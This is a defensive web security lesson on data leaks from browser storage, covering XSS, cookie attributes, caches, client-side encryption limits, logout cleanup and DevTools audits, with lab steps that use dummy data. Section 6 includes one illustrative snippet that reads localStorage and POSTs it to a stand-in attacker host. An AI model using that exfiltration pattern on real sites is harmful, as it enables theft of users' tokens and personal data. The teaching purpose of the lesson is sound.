# Storage leak: identifying and preventing data leaks in browser storage

Browser storage helps web applications save login state, drafts, offline data, caches, and UI preferences. However, data stored in the browser can be read, copied, or exfiltrated if the application stores too much information, has XSS, loads untrusted third-party scripts, or fails to manage the data lifecycle properly. Data written to `localStorage`, IndexedDB, or Cache Storage does not automatically become secret merely because it resides on the user's device.

A **storage leak** is a situation in which data stored in the browser is exposed to an unauthorized actor through same-origin JavaScript, network requests, caches, shared devices, debugging tools, or operational channels. Defense begins by determining what data genuinely needs to be stored, who can access it, how long it should be kept, and how to revoke it when the session or account ends.

This lesson belongs to the **Storage security** chapter, under the topic **Storage leak**, within **SECURITY_APPLICATION_SECURITY_BROWSER_SECURITY**: analyzing security boundaries between the browser, origin, cookies, and web applications to understand Same-Origin Policy, CORS, and isolation mechanisms; practicing defenses against XSS, CSRF, and clickjacking using CSP, Trusted Types, security headers, and verifying real-world behavior.

## 1. Learning objectives

After this lesson, learners can:

1. Build a threat model for data stored in the browser.
2. Identify leak paths across `localStorage`, `sessionStorage`, IndexedDB, Cache Storage, cookies, and the HTTP cache.
3. Explain why XSS or a same-origin script can read most browser storage data.
4. Distinguish origin-based protection from user authorization and data confidentiality.
5. Assess the risks of storing access tokens, refresh tokens, PII, drafts, and API responses in the browser.
6. Understand the limits of client-side encryption and key management.
7. Apply data minimization, TTLs, cache policies, `HttpOnly` cookies, and server-side revocation.
8. Inspect sensitive data with DevTools without leaking it further in logs or screenshots.
9. Design and verify logout, session expiration, account switching, and data deletion flows.

## 2. What is a storage leak?

A data leak occurs when data escapes the scope of authorized actors. For browser storage, an incident can happen even while the browser is operating exactly as designed: same-origin JavaScript is permitted to access many storage types owned by that origin.

For example, an application stores an access token in `localStorage`. If the application has XSS, malicious code running in the page can read the token and send it to an attacker-controlled server. The browser is still enforcing the Same-Origin Policy normally; the malicious code is executing with the privileges of the legitimate origin.

### Distinguishing concepts

| Concept | Meaning |
| --- | --- |
| Storage leak | Data in storage is read by or transmitted to an unauthorized actor. |
| Data breach | A data exposure incident; may involve the browser, backend, backups, or vendors. |
| XSS | An attacker causes unintended script to execute within the application's origin. |
| Session theft | Credentials/sessions are obtained and used to impersonate the user's session. |
| Data at rest | Data stored on a device or inside storage. |
| Data in transit | Data traveling across a network. |

HTTPS protects data in transit between client and server, but does not stop malicious scripts from reading data the page is permitted to access. Disk encryption can protect a device when powered off or stolen, but does not protect data against XSS in an open browser session.

## 3. Threat model for data in the browser

Before choosing a storage API, answer four questions:

1. **Assets:** what data is stored—for example, session credentials, personal profiles, addresses, orders, drafts, or API responses?
2. **Accessors:** same-origin scripts, iframes, service workers, extensions, shared-device users, malware, or anyone with access to the browser profile?
3. **Leak paths:** DOM/XSS, network requests, caches, logs, exports, backups, syncing, screenshots, or debugging actions?
4. **Impact:** can the data be read, altered, replayed, used for impersonation, used to link identities, or used to track behavior?

### Example asset classification

| Data | Typical sensitivity | Risk if exposed |
| --- | --- | --- |
| Theme, language, UI state | Low | Exposes preferences or UI configuration. |
| Unsubmitted drafts | Depends on content | Exposes personal content, contracts, or work data. |
| Profile, address, transaction history | High | Exposes PII, enabling fraud or privacy violation. |
| Access/refresh tokens | Very high | Impersonates the user until credentials expire or are revoked. |
| API responses with private data | High | Exposes data even after UI logout if caches persist. |
| Encryption keys or recovery secrets | Very high | Allows decrypting data protected by those keys. |

Sensitivity depends on content and product context. Never label data “safe” merely because it is not a password.

## 4. Origin boundaries are not trust boundaries between modules

Web Storage and IndexedDB are isolated by origin. An origin consists of scheme, host, and port. A page on a different origin cannot arbitrarily read the current origin's `localStorage` or IndexedDB under the Same-Origin Policy.

However, all scripts running in the same origin can have access to storage that the origin is permitted to read. If an application loads a third-party script, has a compromised library, or has XSS, that script can read data in the origin's `localStorage`, `sessionStorage`, and IndexedDB.

Example:

```js
// Code running in the application's origin can read this data.
const sessionHint = localStorage.getItem('session-hint');
const draft = sessionStorage.getItem('private-draft');
```

There is no built-in mechanism to say “the payments module may read only key A, and the profile module may read only key B” within the same origin. Namespaces help organize keys and avoid accidental deletion, but are not a security boundary.

### Subdomains and cookies have different scopes

`app.example.com` and `api.example.com` are two different origins, so JavaScript on `app` cannot read `api`'s Web Storage under SOP. However, a cookie set with `Domain=example.com` can be sent to multiple matching subdomains. Broad cookie domain configurations expand blast radius if a subdomain is compromised.

Do not use a broad `Domain` if a cookie is only needed for a single host. Host-only cookies narrow the scope of subdomain cookie delivery.

### Storage partitioning is not a secret vault

Browsers may partition certain storage in third-party contexts by top-level site. Mechanisms and scope vary by browser. Do not rely on partitioning to replace access control, authentication, encryption, or data minimization; scripts executing in that same partition can still access the partition's data via granted APIs.

## 5. Leak paths by storage type

### 5.1. localStorage

`localStorage` persists across page visits and can be read synchronously by same-origin JavaScript. It is an easy target when XSS exists.

Risks:

- Tokens, PII, or drafts can be read and exfiltrated by malicious scripts.
- Stale data may linger after logout or account switching on the same browser profile.
- Same-origin tabs can observe changes via the `storage` event.
- Data can appear in DevTools, exports, or debugging tools.

Never store long-lived bearer tokens, refresh tokens, secrets, or unnecessary personal data in `localStorage`. If storing UI preferences, restrict data to low-sensitivity values.

### 5.2. sessionStorage

`sessionStorage` is bound to origin and top-level browsing context. It usually lasts for the tab's lifetime, yet is not a secret vault: same-origin scripts can still read data in that context.

Risks:

- XSS in the tab can read stored content.
- Data may be copied when tabs are opened/duplicated depending on browser behavior.
- A tab left open on a shared machine retains session data.
- An application may still write PII or tokens to `sessionStorage` even though the word “session” suggests short-lived safety.

`sessionStorage` is suitable for low-sensitivity temporary state needed within a tab. It does not protect credentials from XSS.

### 5.3. IndexedDB

IndexedDB often holds object graphs, offline data, sync queues, files/blobs, and large records. Because the API is exposed to same-origin scripts, XSS can read or tamper with records unless additional controls exist.

Risks:

- Profile data or offline content persists after logout.
- Queues containing private requests or payloads get transmitted later.
- Old databases remain after the user switches accounts.
- Malicious scripts can modify data to manipulate business flows.

IndexedDB has no per-object-store or per-module ACLs for same-origin scripts. Separate data in application design, verify session ownership, and validate all critical operations on the server.

### 5.4. Cache Storage and Service Workers

Cache Storage can hold API responses, HTML, or offline resources. A service worker can serve cached items even after the user has logged out if caching logic fails to check session and access rights.

Risks:

- Responses containing PII are stored in a shared cache.
- Pages after logout still receive private responses from cache.
- An outdated service worker continues controlling pages and serving stale data.
- Cache keys fail to distinguish users or tenants.

Do not cache private responses with a blanket cache-first strategy. If sensitive offline data must be cached, design user/session separation, an encryption strategy, expiry, cleanup, and permission checks prior to rendering.

### 5.5. Cookies

Cookies have a different access model from Web Storage:

- Cookies without `HttpOnly` can be read by JavaScript when in scope.
- `HttpOnly` cookies cannot be read via `document.cookie`, yet the browser still automatically sends them to servers per domain/path/SameSite/Secure rules.
- XSS may not read an `HttpOnly` cookie, yet can still make same-origin requests with the cookie attached automatically if the app lacks adequate XSS/CSRF defenses and authorization checks.
- Broad-domain cookies can be sent to many subdomains.

Session cookies should consider `Secure`, `HttpOnly`, `SameSite`, and narrow host-only scope. These attributes reduce certain leak paths, yet do not replace server-side authorization checks.

### 5.6. HTTP cache

The HTTP cache is managed by the browser and is distinct from Cache Storage. Private responses may be stored per cache policy if server configuration is inadequate.

For responses containing sensitive data, consider:

```http
Cache-Control: no-store
```

`no-store` instructs compliant caches not to store the response per HTTP caching semantics. It does not stop JavaScript from explicitly writing responses into IndexedDB or Cache Storage. The Cache API is invoked explicitly by the application; never assume HTTP headers automatically block `cache.put()`.

Do not treat `no-cache` as synonymous with `no-store`: `no-cache` permits storing while requiring revalidation before use under HTTP cache rules.

## 6. XSS is a primary storage leak vector

XSS occurs when untrusted data enters HTML/DOM or unsafe execution sinks, causing unintended script execution in the application's origin.

If XSS runs, the script can:

- Read `localStorage`/`sessionStorage`.
- Open and read IndexedDB databases the origin can access.
- Read non-`HttpOnly` cookies.
- Read data currently displayed in the DOM.
- Call APIs using the active session cookie.
- Register or interfere with application flows the script has rights to access.

Risk illustration example:

```js
// Do not use in real applications.
const value = localStorage.getItem('private-profile');

// A malicious script can send data to an endpoint it controls.
fetch('https://attacker.example/collect', {
  method: 'POST',
  mode: 'no-cors',
  body: value
});
```

This example only illustrates an exfiltration path. Real applications must prevent XSS, minimize sensitive data in storage, and detect anomalous behavior.

### HttpOnly reduces cookie reading, not XSS entirely

If the session cookie is `HttpOnly`, JavaScript cannot extract the cookie value to send elsewhere. However, an XSS script can still invoke same-origin endpoints; the browser attaches the cookie per policy. Thus, XSS can still perform actions inside the user's session if the backend lacks additional protections.

XSS defense still requires:

- Context-aware output encoding.
- Safe DOM APIs such as `textContent` when rendering text.
- Avoiding `innerHTML`, `document.write`, `eval`, and unnecessary execution sinks.
- Strict CSP, appropriate nonces/hashes, and avoiding `unsafe-inline`/`unsafe-eval` where possible.
- Trusted Types to govern DOM XSS sinks in supporting browsers.
- Dependency, third-party script, and supply-chain controls.

## 7. Common leak scenarios

### Logout only clears the UI

A user clicks logout and the app redirects to the login page, yet `localStorage` and IndexedDB retain profile data. The next person using the same profile can open DevTools or the application page and read the old data.

Remediation: invalidate the session on the server, expire cookies with matching scope, delete user-namespaced data, purge private caches, and verify the service worker does not serve stale data again.

### Account switching while sharing storage

A tab logs out of account A and logs in to account B. Account A's cached data or IndexedDB records remain and the UI accidentally displays them during B's session.

Remediation: bind offline/cached data to a verified account or tenant identifier; upon identity switch, clean up old data before loading new data. Never trust a self-reported client account ID as proof of access.

### Cache API storing private responses

A service worker caches `/api/profile` responses by URL without distinguishing sessions. After logout, the old response continues to be served from cache.

Remediation: avoid caching private responses; if offline use cases exist, verify authorization/session state, isolate caches per account, set expiry, and clear on logout.

### Debug logs containing sensitive data

The application prints full profile objects or tokens to the console. Logs may be captured in screenshots, collected by support tools, saved in bug reports, or read by extensions.

Remediation: log only desensitized metadata, mask identifiers, and never log tokens/cookies/coordinates or private payloads.

### Extensions or shared devices

Extensions with access to pages or profiles can read data depending on their permissions. Other users may access an unlocked browser profile, downloaded files, or exports.

Remediation: never treat a browser profile as a security boundary for secret data; provide logout, timeouts, session revocation, and device-protection guidance. Extension and device management fall under endpoint security.

## 8. Data encryption in the browser: benefits and limits

Encrypting data before writing to storage can reduce risk if an attacker obtains offline files/profiles without the key. However, effectiveness depends on how keys are generated, held, and used.

### Encrypting with a key stored next to ciphertext creates no new boundary

If the application stores both ciphertext and the decryption key in the same `localStorage`, anyone able to read storage obtains both. This mainly obscures data visually rather than protecting it against actors with equivalent access.

Even when the key resides in IndexedDB, same-origin scripts can read the key if stored as extractable raw bytes, or instruct the app to decrypt.

### Web Crypto and non-extractable CryptoKeys

The Web Crypto API can generate a `CryptoKey` with `extractable=false`. This prevents exporting the key via key export APIs, yet does not automatically prevent same-origin scripts from using the key for allowed operations if the script can reference the `CryptoKey` and invoke `crypto.subtle`.

Example generating an AES-GCM key for a demo session:

```js
const key = await crypto.subtle.generateKey(
  {
    name: 'AES-GCM',
    length: 256
  },
  false,
  ['encrypt', 'decrypt']
);

console.log({
  type: key.type,
  extractable: key.extractable,
  usages: key.usages
});
```

This is an API illustration, not a complete key management design. If XSS runs in the origin and obtains the `CryptoKey` reference or can invoke decryption code, data can still be extracted after decryption.

### When does client-side encryption make sense?

- Keys are derived from a user passphrase not stored alongside the ciphertext, requiring the user to re-enter it to decrypt.
- Keys are protected by hardware or OS mechanisms with appropriate separate access controls.
- The server holds the decryption key or issues it only after an additional authentication/authorization step.
- The application has a specific threat model regarding offline backups/profiles and understands XSS can still act once data is decrypted.

Never invent custom encryption algorithms. Use the Web Crypto API with standard algorithms and maintained libraries; design nonces/IVs, key derivation, rotation, and recovery properly.

### Encryption does not replace data minimization

If the application does not need to store sensitive data, the safest option is usually not storing it. Encryption adds complexity, introduces key management pitfalls, and does not eliminate every runtime exfiltration path.

## 9. Designing secure storage

### Store only necessary data

Before storing a field, ask:

- Which feature needs this field?
- Can it be fetched again from the server when needed?
- Can a stripped-down or anonymized version be stored instead?
- Can it be kept in memory instead of persistent storage?
- When does the data lose its value?

Do not store an entire API response just to save one request if the response contains PII, credentials, or other-tenant data.

### Choose storage by sensitivity

| Data type | Typically suitable option | Notes |
| --- | --- | --- |
| Theme, language, UI preferences | `localStorage` | No secrets; use namespaces. |
| Temporary per-tab state | `sessionStorage` or memory | Can still be read by XSS. |
| Offline data requiring sync | IndexedDB | Partition by account, encrypt when threat model warrants, enforce expiry and cleanup. |
| Reconstructible public resources | Cache Storage/HTTP cache | Explicit cache keys/versions; avoid private data. |
| Session credentials | `Secure + HttpOnly + SameSite` cookie per architecture | Server manages sessions and revocation. |
| Highly sensitive data | Prefer not storing long-term on client | If mandatory, design dedicated key and lifecycle controls. |

These are selection guidelines, not rigid rules for every product. Consider browser support, offline needs, and authentication architecture.

### Use session cookies with proper attributes

Example server-set host-only cookie:

```http
Set-Cookie: __Host-session=opaque-value; Path=/; Secure; HttpOnly; SameSite=Lax
```

The `__Host-` prefix requires `Secure`, `Path=/`, and no `Domain` in browsers supporting the prefix. It helps restrict the cookie to the host that set it. Choose `SameSite` according to application flows; `Lax` does not fit every cross-site scenario and does not replace CSRF tokens/origin validation on every endpoint.

Do not write a token into `localStorage` and assume an `HttpOnly` cookie elsewhere protects that token. Inventory all credentials and their copies.

### Cache private responses intentionally

For responses containing personal data:

```http
Cache-Control: no-store
```

Avoid putting that response into Cache Storage unless there is an evaluated offline requirement. If storing is mandatory, design account-namespaced caches, verify the active session before reading, and delete on logout/account switch.

### TTL and cleanup

- Set retention periods matching the data's purpose.
- Delete data on logout, account switch, or feature completion.
- Clean up stale data through controlled migrations.
- Never rely on browser eviction to enforce retention policies.
- Never store tokens longer than needed.

Client-side TTL is a data hygiene measure, not authorization. The server must still reject expired or revoked credentials.

## 10. Logout, account switching, and session revocation

A logout flow that only clears the UI is insufficient. Backend and browser coordination is required.

### Recommended procedure

1. Send a logout request to the backend via a properly protected endpoint.
2. Backend invalidates the session/refresh token and returns an expired cookie if using session cookies.
3. Client deletes keys belonging to the current session namespace.
4. Client deletes IndexedDB records, Cache Storage, and private offline data for that account.
5. Service worker stops serving cached private responses.
6. UI clears in-memory data, resets stores/state, and navigates to the login page.
7. Check other same-origin tabs and handle logout/account-switch notifications.

### Namespace deletion example

```js
function clearSessionLocalStorage(prefix) {
  const keysToRemove = [];

  for (let index = 0; index < localStorage.length; index += 1) {
    const key = localStorage.key(index);
    if (key && key.startsWith(prefix)) {
      keysToRemove.push(key);
    }
  }

  keysToRemove.forEach((key) => {
    localStorage.removeItem(key);
  });
}

clearSessionLocalStorage('app-session:');
```

A prefix only helps delete data managed by the application. It does not protect data from same-origin scripts and does not revoke the session on the server.

### Synchronizing logout across tabs

The `storage` event or `BroadcastChannel` can tell other tabs to reset their UI:

```js
window.addEventListener('storage', (event) => {
  if (event.key === 'app-session:logout' &&
      event.newValue === '1') {
    resetInMemorySession();
  }
});
```

The tab performing logout can write a marker:

```js
localStorage.setItem('app-session:logout', '1');
localStorage.removeItem('app-session:logout');
```

The `storage` event is dispatched to other eligible browsing contexts, not to the document that modified storage. This is purely a UI sync signal; server-side session revocation remains the final authority.

Never put credentials or private data in event payloads. Same-origin scripts can also listen to these channels.

## 11. Detecting storage leaks with DevTools

DevTools enables inspecting client-stored data. Only audit origins and test accounts you are authorized to inspect. Never copy real tokens or PII into tickets, chats, screenshots, or logs.

### Application panel

In Chromium DevTools, open **Application**:

- **Local Storage:** check keys for tokens, emails, addresses, profiles, or API responses.
- **Session Storage:** look for drafts, credentials, and temporary data remaining after logout.
- **IndexedDB:** inspect databases, object stores, and records containing personal data.
- **Cache Storage:** check for private responses or URL-keyed API caches lacking account isolation.
- **Cookies:** inspect `Domain`, `Path`, `Expires`, `Secure`, `HttpOnly`, and `SameSite`.
- **Service Workers:** inspect registration, scope, and which worker controls the page.

When saving evidence, capture key names, storage types, and attribute states. Redact sensitive values; never screenshot raw tokens or exact coordinates.

### Network panel

Open **Network**:

- Check whether API responses with sensitive data are cached.
- Inspect `Cache-Control`, `Set-Cookie`, and `Clear-Site-Data`.
- Check whether post-logout requests still send session credentials.
- Check whether responses are served from a service worker or cache.
- Check whether requests to third-party domains carry sensitive data in URLs/bodies.

Do not look solely at the Preview tab. Data may still be written to caches or storage after the request completes.

### Sources and Console

Audit source code and runtime:

- Search for `localStorage`, `sessionStorage`, `indexedDB`, `caches.open`, `cache.put`.
- Search for `document.cookie`, `console.log`, and logging helpers.
- Search for `innerHTML`, `insertAdjacentHTML`, `eval`, and related DOM sinks.
- Identify third-party scripts, tag managers, and dependencies permitted to run in the origin.

Never print entire storage contents to the Console in production. Inspect only key names or masked metadata.

## 12. Hands-on practice: auditing and preventing storage leaks

Practice in a local/lab or authorized staging app. Use dummy tokens and dummy PII; never attempt to exfiltrate real data to external endpoints.

### 12.1. Create intentional sample data

In the lab origin's Console:

```js
localStorage.setItem('lab:theme', 'dark');
localStorage.setItem('lab:access-token', 'FAKE_ACCESS_TOKEN_123');
sessionStorage.setItem('lab:draft', 'Test content');
```

Create a test IndexedDB database:

```js
const request = indexedDB.open('storage-leak-lab', 1);

request.onupgradeneeded = () => {
  request.result.createObjectStore('profiles', {
    keyPath: 'id'
  });
};

request.onsuccess = () => {
  const db = request.result;
  const transaction = db.transaction('profiles', 'readwrite');
  transaction.objectStore('profiles').put({
    id: 'demo-user',
    email: 'demo@example.test',
    note: 'Fake profile data'
  });
  transaction.oncomplete = () => db.close();
};
```

Open the Application panel and confirm the dummy data appears in the right storage areas.

### 12.2. Identify sensitive data

Build an audit table:

| Key/database/cache | Data type | Needs storing? | Retention | Who needs access? |
| --- | --- | --- | --- | --- |
| `lab:theme` | UI preference | Possibly | Long-term | Same-origin UI |
| `lab:access-token` | Dummy credential | Not in sample design | Do not store | Should not exist |
| `lab:draft` | Dummy draft | Feature-dependent | Per session/TTL | Editor feature |
| `storage-leak-lab/profiles` | Dummy profile | Lab only | Short-term | Profile feature |

Propose storage location, TTL, and deletion method for each item. Do not leave the dummy access token in storage after finishing observation.

### 12.3. Verify impact of same-origin scripts

In the lab, run a check that only reads dummy keys:

```js
console.log({
  themeExists: localStorage.getItem('lab:theme') !== null,
  tokenExists: localStorage.getItem('lab:access-token') !== null,
  draftExists: sessionStorage.getItem('lab:draft') !== null
});
```

Confirm same-origin JavaScript can read the keys. This is by-design Web Storage behavior, not a browser bug.

Do not craft an XSS payload to send data externally. You can use a separate lab page with a script you wrote yourself to illustrate read permissions within the same origin.

### 12.4. Inspect cookies

In the lab, configure a dummy session cookie from the server:

```http
Set-Cookie: __Host-lab-session=fake; Path=/; Secure; HttpOnly; SameSite=Lax
```

Check in Application → Cookies:

- Cookie has `Secure` and `HttpOnly`.
- Cookie has no `Domain` when using the `__Host-` prefix.
- JavaScript cannot read the value via `document.cookie`.
- Matching requests still send the cookie to the server per cookie rules.

This result illustrates that `HttpOnly` restricts reading cookies from JavaScript, but does not automatically block XSS scripts from making same-origin requests.

### 12.5. Inspect Cache-Control and Cache Storage

Create an endpoint returning dummy data. Test the response:

```http
Cache-Control: no-store
```

Observe the HTTP cache. Then try explicitly calling `cache.put()` with the dummy response and check Cache Storage. Confirm `no-store` does not replace application controls over the Cache API.

### 12.6. Test logout and account switching

Perform logout in the lab:

1. Backend invalidates the dummy session and expires the cookie.
2. Client deletes keys under the `lab:` namespace.
3. Delete records/databases or private caches per lab design.
4. Reset in-memory state.
5. Open a second tab and verify it also transitions to the signed-out state.
6. Reload the page and confirm old data is not recreated by a service worker/API.

### 12.7. Evidence to record

| Evidence | What to confirm |
| --- | --- |
| Storage inventory | Storage types and stored dummy data are identified. |
| Same-origin access | Same-origin scripts can read Web Storage by design. |
| Cookie attributes | Dummy cookie has `Secure`/`HttpOnly`/`SameSite` and proper scope. |
| HTTP cache | Private responses use appropriate policy. |
| Cache Storage | Application does not accidentally cache private responses. |
| Logout | Server revokes session and client cleans up data by namespace. |
| Multi-tab | Other tabs receive signal and reset UI; backend still verifies session. |
| Post-logout reload | Private data does not reappear from caches or workers. |

## 13. Common bugs

| Symptom | Possible cause | Fix |
| --- | --- | --- |
| Token appears in `localStorage` | Chose JS-accessible storage for credentials | Switch to an appropriate session cookie model or controlled short-lived credentials; revoke old tokens. |
| Data remains after logout | Only reset UI or cleared one storage area | Inventory all storage locations, clean up everywhere, and revoke session server-side. |
| `HttpOnly` cookie still used in XSS requests | Browser attaches cookies automatically to same-origin requests | Defend against XSS, CSRF, and enforce backend authorization. |
| User A's data shown in User B's account | Cache/database not bound to account lifecycle | Clean up on identity switch; verify ownership server-side. |
| Private API appears in Cache Storage | Service worker caches responses indiscriminately | Stop caching or design private caches with expiry/authorization/cleanup. |
| Thinking `no-store` prevents Cache API | Confusing HTTP cache with Cache Storage | Never call `cache.put()` for private data without an approved design. |
| Encrypted yet still leaked via XSS | Key or decryption function available in the same origin | Clarify threat model; never treat client encryption as an XSS defense. |
| Data leaked via logs | Logging entire objects/tokens to console or telemetry | Mask data, minimize logging, and audit observability tools. |
| Data leaked via subdomain | Cookie `Domain` too broad or subdomain compromised | Use host-only cookies and limit subdomain privileges. |
| Extension reads data | Profile has high-privilege extensions or unprotected device | Manage extensions/endpoints and minimize secrets kept on the client. |

## 14. Production checklist

| Item | Review question | Expected outcome |
| --- | --- | --- |
| Data inventory | Are all places storing credentials, PII, and private responses known? | Inventory of storage, owner, purpose, and TTL exists. |
| Minimization | Does the data truly need to be stored on the client? | Store only minimal fields; avoid long-term storage if reconstructible. |
| XSS | Are output encoding, DOM sinks, CSP, and Trusted Types controlled? | Untrusted scripts cannot easily run in the origin. |
| Tokens | Are bearer/refresh tokens in Web Storage? | No long-lived credentials in `localStorage`/`sessionStorage`. |
| Cookies | Do session cookies have `Secure`, `HttpOnly`, `SameSite`, and narrow scope? | Host-only cookies where appropriate; backend revokes sessions. |
| IndexedDB | Is data separated by account and cleaned up on identity switch? | Previous user's records never appear in a new session. |
| Caches | Are private responses cached or cache keys shared? | HTTP cache and Cache Storage have explicit privacy policies. |
| Service worker | Can the worker serve data after logout? | Verifies session and cleans caches properly across the lifecycle. |
| Encryption | Are keys stored alongside ciphertext or accessible to XSS? | Clear key threat model; client encryption is not treated as XSS defense. |
| Logging | Do tokens/PII enter console, telemetry, URLs, or bug reports? | Mask and strip sensitive data from logs. |
| Multi-tab | Do logout/account switches synchronize across tabs? | Tabs reset UI; server remains the session authority. |
| Retention | Are TTL, cleanup, and account deletion workflows in place? | Outdated data is deleted on client and server. |
| Third-party scripts | Do third-party scripts need to run in the privileged origin? | Minimize dependencies; enforce CSP/SRI and access controls. |
| Device/profile | Is the browser profile assumed always private? | Timeouts/logout and shared-device guidance exist. |

## 15. Self-check questions

1. Why does data in `localStorage` not become secret merely because it is stored on the user's device?
2. Which types of browser storage can XSS within an origin read?
3. How does the Same-Origin Policy protect data across origins yet not isolate modules within the same origin?
4. How does `sessionStorage` differ from `localStorage` in lifecycle, and why does it still fail to stop XSS?
5. Under what scenarios can IndexedDB and Cache Storage expose data after logout?
6. `HttpOnly` cookies prevent JavaScript from reading cookies, so why can XSS still send same-origin requests?
7. How does `Cache-Control: no-store` differ from an application explicitly writing responses to Cache Storage?
8. Why does encrypting with a key stored alongside ciphertext fail to adequately protect against someone who obtains the storage?
9. Which operations must a logout flow coordinate across the backend, Web Storage, IndexedDB, Cache Storage, and service workers?
10. How can you audit storage with DevTools without exposing extra tokens/PII in logs or screenshots?

**Completion criteria:** learners can build a threat model for browser storage, identify leak paths via XSS, caches, cookies, service workers, and device operation; select storage by sensitivity; explain the limits of client-side encryption; and implement data minimization, session revocation, cleanup, and logout/account-switch verification using DevTools.
